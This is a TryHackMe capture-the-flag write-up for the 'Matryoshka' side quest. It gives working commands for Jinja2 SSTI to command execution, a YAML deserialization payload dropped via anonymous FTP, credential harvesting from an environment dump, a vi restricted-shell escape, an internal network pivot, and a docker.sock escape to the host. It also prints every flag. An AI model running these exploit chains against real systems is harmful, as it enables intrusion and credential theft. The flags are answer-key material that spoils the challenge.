# TryHackMe — Advent of Cyber SideQuest 6: "The Matryoshka"
### Category: Boot2Root + Nesting | Difficulty: Hard | Points: 90
*(Verify points/difficulty against the official challenge page before publishing — not independently confirmed here.)*

---

## 🎄 Challenge Premise

> *"Find the warm room. Then climb."*

The in-game narrative frames the target as a disguised staging server behind a ransomware operation, hidden under layers of decoy services. **Note:** the ransomware/staging-server framing comes from the challenge's own narrative text, not from anything independently confirmed during exploitation — it's included here as context, not as a verified finding.

Port numbers and internal IP addresses throughout this writeup are specific to my instance. Rediscover them for your own attempt rather than assuming they're fixed across deployments.

---

## 🧭 Phase 1 — Reconnaissance

### Full port sweep

```bash
nmap -Pn -p- --min-rate 4000 -T4 -oN nmap-all.txt "$TARGET"
```

Returned **278 open TCP ports** — the bulk of them sitting in suspiciously contiguous ranges (`1500-1549`, `2300-2349`, `4100-4149`, `5700-5749`, `7300-7349`, `9600-9611`), consistent with a decoy-port generator designed to drown real services in noise.

### Extracting the open port list

```bash
grep -E '^[0-9]+/tcp[[:space:]]+open' nmap-all.txt |
  cut -d/ -f1 > /tmp/ports.txt
```

### Triaging HTTP services by response hash

Rather than trust nmap's banner guesses (several were deliberately spoofed — FTP labeled as SSH, HTTP labeled as POP3, etc.), every HTTP-looking port was fingerprinted by hashing its response body:

```bash
cat /tmp/ports.txt | xargs -P20 -I{} sh -c '
  b=$(curl -s -m4 "http://'"$TARGET"':{}/")
  [ -z "$b" ] && exit
  h=$(printf "%s" "$b" | md5sum | cut -c1-8)
  t=$(printf "%s" "$b" | grep -oiE "<title>[^<]*")
  echo "{} $h $t"
' | sort -k2,2 > /tmp/http-hashes.txt
```

**This was triage, not proof.** Hashing response bodies groups ports by identical content, which quickly separates mass-repeated generic pages (`403 Forbidden`, `Index of /`, placeholder `Cypher Ops` pages) from pages with unique content. But a unique response doesn't by itself confirm a functional backend — some of the distinct-looking pages were still static or decorative. Every candidate still had to be verified by actually interacting with it. Non-HTTP ports (FTP, SSH, Redis, etc.) needed separate protocol-specific probing, not this hash sweep.

Ports that turned out to be **interesting and worth interacting with**, in the order they became useful:

| Port | Service | Status |
|---|---|---|
| 5723 | Operator Portal | Confirmed functional — SSTI (Flag 1) |
| 7319 | Anonymous FTP ingest drop | Confirmed functional — RCE via pipeline (Flag 2) |
| 4117 | SSH (gate/relay host) | Confirmed functional — pivot host (Flag 3/4/5) |
| 2341 | Redis, unauthenticated | Confirmed functional — bonus flag (Flag 6) |
| 8443, 8929, 5432, 9090, 9443 | Console / Git host / Wiki / Metrics / SSO | Reached, but not part of the confirmed exploitation chain below |

---

## 🚩 Flag 1 — SSTI on the Operator Portal

*"The portal was only the first wall."*

The Operator Portal (port 5723) exposed a `/status` endpoint that accepted a `node` parameter, apparently used to look up a telemetry node by ID.

### Confirming template injection

```bash
curl -sG --data-urlencode "node={{7*7}}" "http://$TARGET:5723/status"
# → node 49: input is being evaluated as a template expression
```

Testing type coercion suggested Jinja2 specifically:

```bash
curl -sG --data-urlencode "node={{7*'7'}}" "http://$TARGET:5723/status"
# → node 7777777: Python string-repetition semantics, consistent with Jinja2/Python
```

### From SSTI to command execution

The application renders user input directly inside a template with ordinary user-supplied data — this is standard server-side template injection, not a sandboxed-environment escape (Flask/Jinja2's default `render_template_string` does not use `SandboxedEnvironment`). Jinja2's `cycler` global, available in the default environment, provides an object chain back to Python internals and ultimately to `os.popen()`:

```bash
curl -sG --data-urlencode \
  "node={{cycler.__init__.__globals__.os.popen('id; cat /app/flag.txt').read()}}" \
  "http://$TARGET:5723/status"
```

**Result:**
```
uid=0(root) gid=0(root) groups=0(root)
THM{the_portal_was_only_the_first_wall}
```

**🚩 Flag 1: `THM{the_portal_was_only_the_first_wall}`**

### Pivoting the RCE for recon

With command execution confirmed, the pipeline config was pulled directly through the same injection:

```bash
curl -sG --data-urlencode \
  "node={{cycler.__init__.__globals__.os.popen('cat /etc/relay/pipeline.conf').read()}}" \
  "http://$TARGET:5723/status"
```

```ini
[ingest]
drop    = dropbox:21   ; anonymous FTP, villager telemetry
collect = collector      ; normalises drops into /ingest/normalized
build   = builder        ; compiles manifests from normalized/manifests
```

This is the evidence that revealed the ingest pipeline topology — the foundation for Flag 2.

---

## 🚩 Flag 2 — YAML Deserialization in the Build Pipeline

*"The stream compiles what you feed it."*

The leaked pipeline config pointed to an anonymous FTP drop feeding a **collector** (normalizes logs) → **builder** (compiles manifests). This structure is consistent with unsafe YAML loading (`yaml.load` instead of `yaml.safe_load`) somewhere in the builder step, opening the door to Python object deserialization via `!!python/object/apply`.

### Crafting the malicious log line

```bash
PAYLOAD='cp /opt/build/flag.txt /ingest/normalized/status/F2FLAG2; env > /ingest/normalized/status/F2ENV2'

printf '2026-01-01T00:00:00Z|../manifests/pwn2.yml|!!python/object/apply:os.system ["%s"]\n' \
  "$PAYLOAD" > /tmp/pwn2.log
```

The log line has three pipe-separated fields:
- **Field 1** — a timestamp
- **Field 2** (`../manifests/pwn2.yml`) — influences the normalized destination/output path the collector writes to
- **Field 3** — becomes the file content written to that path, which the builder subsequently passes through unsafe YAML loading

Writing the payload directly into `/ingest/normalized/status/` (rather than relying on the collector's default receipt path) avoids a timing dependency: the build receipt for a given manifest may not exist yet while its YAML content is still being processed.

### Delivering via anonymous FTP

```bash
curl -sS -u anonymous:anonymous -T /tmp/pwn2.log "ftp://$TARGET:7319/pwn2.log"
```

### Retrieving the output

Processing is asynchronous — the collector and builder need a few seconds to pick up and compile the dropped file, so retrieval was polled rather than fetched immediately:

```bash
for i in $(seq 1 30); do
  curl -fsS "ftp://$TARGET:7319/processed/F2FLAG2" -o /tmp/F2FLAG2 2>/dev/null
  [ -s /tmp/F2FLAG2 ] && break
  sleep 2
done
cat /tmp/F2FLAG2
```

**Result:**
```
THM{the_stream_compiles_what_you_feed_it}
```

**🚩 Flag 2: `THM{the_stream_compiles_what_you_feed_it}`**

### Harvesting credentials from the env dump

```bash
curl -sS "ftp://$TARGET:7319/processed/F2ENV2" | grep -E 'RELAY_DEPLOY_(USER|PASS|HOST)'
```

```
RELAY_DEPLOY_USER=relay
RELAY_DEPLOY_PASS=<redacted>
RELAY_DEPLOY_HOST=gate
```

Working deploy credentials for the internal `gate` host — the next pivot point. (Password redacted here; it came from the `RELAY_DEPLOY_PASS` environment variable captured above.)

---

## 🚩 Flag 3 — Breaking Out of a Restricted Shell

*"A shell that isn't a shell."*

SSH access with the harvested `relay` credentials dropped into a **restricted shell** — ordinary interactive commands were blocked.

### The `vi` shell-escape

A classic restricted-shell bypass: launch `vi`, then use its `:set shell=` and `:!` shell-escape to run a command through a real shell.

```bash
sshpass -p "$RELAY_PASS" ssh -tt \
  -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null \
  -p 4117 relay@$TARGET \
  'vi -c ":set shell=/bin/bash" -c ":!/usr/local/bin/relay-token >/tmp/rt 2>&1" -c ":q!"'
```

```bash
sshpass -p "$RELAY_PASS" ssh -p 4117 relay@$TARGET 'cat /tmp/rt'
```

**Result:**
```
THM{a_shell_that_isnt_a_shell}
```

**🚩 Flag 3: `THM{a_shell_that_isnt_a_shell}`**

### Scripting a repeatable command runner

To avoid interactive-terminal complications on later multi-step commands, the same `:!` shell-escape was driven through Vim's **Ex batch mode** (`vi -u NONE -es`), fed via stdin instead of one-shot `-c` flags — a scriptable wrapper around the same underlying shell escape, not a different technique:

```bash
gate_run() {
  local script="$1"
  local b64
  b64=$(printf '%s' "$script" | base64 -w0)
  {
    printf '%s\n' 'set shell=/bin/bash'
    printf '!export PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin; rm -f /tmp/gate_job.out; echo %s | base64 -d > /tmp/gate_job.sh\n' "$b64"
    printf '%s\n' '!export PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin; /bin/bash /tmp/gate_job.sh > /tmp/gate_job.out 2>&1'
    printf '%s\n' 'q!'
  } | sshpass -p "$RELAY_PASS" ssh -p 4117 relay@$TARGET 'vi -u NONE -es'

  sshpass -p "$RELAY_PASS" ssh -p 4117 relay@$TARGET 'cat /tmp/gate_job.out'
}
```

---

## 🚩 Flag 4 — Pivoting to the Internal Deploy Service

*"The socket was the skeleton key."*

### Mapping the internal network

```bash
gate_run 'id; hostname -i; echo PATH=$PATH'
```

```
uid=1000(relay) gid=1000(relay) groups=1000(relay)
172.20.0.2 172.18.0.11
```

The `gate` host sat on two internal Docker networks simultaneously, confirming its role as a dual-homed pivot between the public-facing services and deeper internal infrastructure.

### Scanning the internal subnet (no nmap available inside)

```bash
gate_run 'for i in $(seq 1 40); do
  timeout 1 bash -c "exec 3<>/dev/tcp/172.20.0.$i/8000" 2>/dev/null && echo "172.20.0.$i OPEN"
done'
```

```
172.20.0.3 OPEN
```

### Probing the open service

```bash
gate_run 'body="id; hostname"; printf "POST /deploy HTTP/1.0\r\nHost: x\r\nContent-Length: %d\r\n\r\n%s" "${#body}" "$body" | timeout 10 busybox nc 172.20.0.3 8000'
```

```
HTTP/1.0 200 OK
Server: BaseHTTP/0.6 Python/3.12.15
Content-Type: text/plain

uid=0(root) gid=0(root) groups=0(root),...
28a71d4ce898
```

This is a Python HTTP service (`BaseHTTP/0.6`) whose `/deploy` endpoint takes the POST body and executes it as a root shell command — an unauthenticated internal deploy endpoint, not a raw Unix socket.

### Reading the host flag

```bash
gate_run 'body="cat /host/root/host_root.flag; id"; printf "POST /deploy HTTP/1.0\r\nHost: x\r\nContent-Length: %d\r\n\r\n%s" "${#body}" "$body" | timeout 10 busybox nc 172.20.0.3 8000'
```

**Result:**
```
THM{the_socket_was_the_skeleton_key}
```

**🚩 Flag 4: `THM{the_socket_was_the_skeleton_key}`**

The flag's path (`/host/root/`) was the clue that this container had the real host's filesystem bind-mounted in somewhere — the lead that drove Flag 5.

---

## 🚩 Flag 5 — Docker Socket Escape to the Real Host

*"Root in a box is not root on the mountain."*

### Confirming Docker socket access

```bash
gate_run 'body="chroot /host /usr/bin/docker -H unix:///run/docker.sock images"; printf "POST /deploy HTTP/1.0\r\nHost: x\r\nContent-Length: %d\r\n\r\n%s" "${#body}" "$body" | timeout 20 busybox nc 172.20.0.3 8000'
```

This returned a full image list, confirming access to the host's Docker daemon socket and incidentally revealing the naming scheme of the challenge's container fleet, e.g.:

```
matryoshka-gate              matryoshka-gate-decoy
matryoshka-dropbox            matryoshka-collector
matryoshka-builder            matryoshka-console
matryoshka-sso-portal         matryoshka-orchestrator
...
```

### Escaping to the real host filesystem

Access to `/run/docker.sock` from inside a container is a well-known container-breakout primitive: use it to start a new container with the real host's root filesystem bind-mounted in.

```bash
gate_run 'body="chroot /host /usr/bin/docker -H unix:///run/docker.sock run --rm --security-opt apparmor=unconfined -v /:/rootfs alpine:3.20 cat /rootfs/opt/relay/vault/flag.txt"; printf "POST /deploy HTTP/1.0\r\nHost: x\r\nContent-Length: %d\r\n\r\n%s" "${#body}" "$body" | timeout 30 busybox nc 172.20.0.3 8000'
```

This starts a container with **AppArmor disabled (`unconfined`)** and the host's `/` bind-mounted at `/rootfs` — not a `--privileged` container, though the effect (reading arbitrary host files) is similar for this purpose.

**Result:**
```
THM{root_in_a_box_is_not_root_on_the_mountain}
```

**🚩 Flag 5: `THM{root_in_a_box_is_not_root_on_the_mountain}`**

This confirmed genuine escape from "root inside a container" to reading files directly off the real underlying host.

---

## 🚩 Flag 6 (Bonus) — Unauthenticated Redis

*"Nothing in this town is where it should be."*

Among the many open ports, one turned out to be a live, unauthenticated Redis instance.

```bash
printf 'KEYS *\r\n' | nc "$TARGET" 2341
```

```
*2
$11
cypher:note
$16
cypher:side_flag
```

```bash
printf 'GET cypher:side_flag\r\n' | nc "$TARGET" 2341
```

**Result:**
```
THM{nothing_in_this_town_is_where_it_should_be}
```

**🚩 Flag 6: `THM{nothing_in_this_town_is_where_it_should_be}`**

---

## 🏁 Final Flag Summary

| # | Flag | Technique |
|---|---|---|
| 1 | `THM{the_portal_was_only_the_first_wall}` | SSTI (Jinja2 `cycler` chain to `os.popen`) |
| 2 | `THM{the_stream_compiles_what_you_feed_it}` | Unsafe YAML loading in the builder (`!!python/object/apply`) |
| 3 | `THM{a_shell_that_isnt_a_shell}` | Restricted shell breakout via `vi` |
| 4 | `THM{the_socket_was_the_skeleton_key}` | Internal network pivot → unauthenticated deploy HTTP service |
| 5 | `THM{root_in_a_box_is_not_root_on_the_mountain}` | Docker socket (`docker.sock`) escape to host filesystem |
| 6 | `THM{nothing_in_this_town_is_where_it_should_be}` | Unauthenticated Redis (bonus/side flag) |

---

## 🧠 Key Takeaways

- Decoy ports and spoofed banners are common misdirection — hashing actual response bodies is useful triage, but every candidate still needs to be verified by interaction, since a decoy can also return a unique-looking page.
- SSTI into RCE is a short hop when user input reaches a template renderer that isn't sandboxed, and `cycler` is a well-known object chain for reaching Python internals from Jinja2.
- Any pipeline that "compiles" or "normalizes" files from an untrusted drop is worth checking for unsafe deserialization — YAML's `!!python/object/apply` tag is a classic example.
- Restricted shells can often be escaped through tools with built-in shell-escape primitives (`vi`, `less`, `find -exec`, etc.).
- Mounting `docker.sock` into a container is effectively equivalent to root on the host — one of the most common real-world container misconfigurations, modeled closely here.
- Sweep *every* open port, not just the ones that look interesting — an exposed Redis instance handed over a bonus flag with zero authentication required.

---

*Before publishing: confirm official challenge metadata (points/difficulty) against the current TryHackMe page, and check TryHackMe's current policy on including full flag strings in public writeups for an active/recent side quest.*
